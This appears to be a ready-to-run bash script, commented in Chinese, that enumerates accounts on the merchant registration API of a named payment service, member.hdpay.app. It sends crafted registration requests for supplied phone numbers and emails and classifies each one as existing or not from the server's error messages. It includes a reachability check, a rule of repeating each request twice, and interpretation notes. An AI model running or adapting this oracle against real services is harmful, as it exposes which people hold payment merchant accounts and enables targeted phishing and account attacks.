#!/usr/bin/env bash
# HDPay 商户后台 member.hdpay.app —— /merchApi/system/home/register 匿名账号存在性 oracle
# 用法: OUT=./enum.out ./hdpay_merchapi_register_oracle.sh 13888888888 13000000001 zz16079a@mailinator.com
# 说明: 每条账号打 2 次，两次一致才计结论；password/jyPassword 必须是两个不同的 sha256[:20]

set -u
HOST="${HOST:-member.hdpay.app}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
API="https://$HOST/merchApi/system/home/register"
PA=$(printf 'a1' | sha256sum | cut -c1-20)   # 前端口径 sha256(明文)[:20]，随意但必须是合法 40 位 hex
PB=$(printf 'b2' | sha256sum | cut -c1-20)   # 必须与 PA 不同！相同会先被「不允许相同」拦掉

req() {  # $1 = account
  curl -s --noproxy '*' -A "$UA" -X POST "$API" \
    --data-urlencode "account=$1" \
    --data-urlencode "password=$PA" \
    --data-urlencode "jyPassword=$PB" \
    --data-urlencode 'nickName=p16079' \
    --data-urlencode 'code=000000' \
    -w '\n%{http_code}'
}

# ---------- 0) 通道阴性对照：该前缀必须匿名可达且返回应用层 JSON ----------
echo '[ctr] GET /merchApi/system/home/mustPromotionCode'
curl -s --noproxy '*' -A "$UA" -w '\n%{http_code}\n' \
  "https://$HOST/merchApi/system/home/mustPromotionCode"
# 期望: {"code":200,"data":"false","message":"获取成功"} + 200
# 若不是 → 代理/边缘挑战页接管，先修通道再继续

# ---------- 1) 多账号各 2 次 ----------
for ACC in "$@"; do
  for i in 1 2; do
    R=$(req "$ACC")
    VERDICT=UNKNOWN
    case "$R" in
      *无效账号*)        VERDICT=EXISTS ;;
      *验证码已过期*)    VERDICT=NOT_EXISTS ;;
      *不允许相同*)      VERDICT=ARG_ERROR ;;
      *验证码错误*|*验证码不正确*) VERDICT=PATCHED ;;
    esac
    echo "$ACC[$i] -> $VERDICT"
    echo "$ACC[$i] -> $VERDICT :: $R"
  done
done

# ---------- 判据 ----------
#  无效账号        => 该手机号/邮箱已是本平台商户账号
#  验证码已过期    => 未注册（未进入商户表）
#  不允许相同      => password 与 jyPassword 传成同一值，请求未触及账号判断
#  验证码错误/不正确 => 实例已改版，账号判断被挪到短信校验之后，本条不成立
# 失败兜底: 两种账号同文案 / 全 401 / 全 HTML = 通道或改版问题，不要按枚举报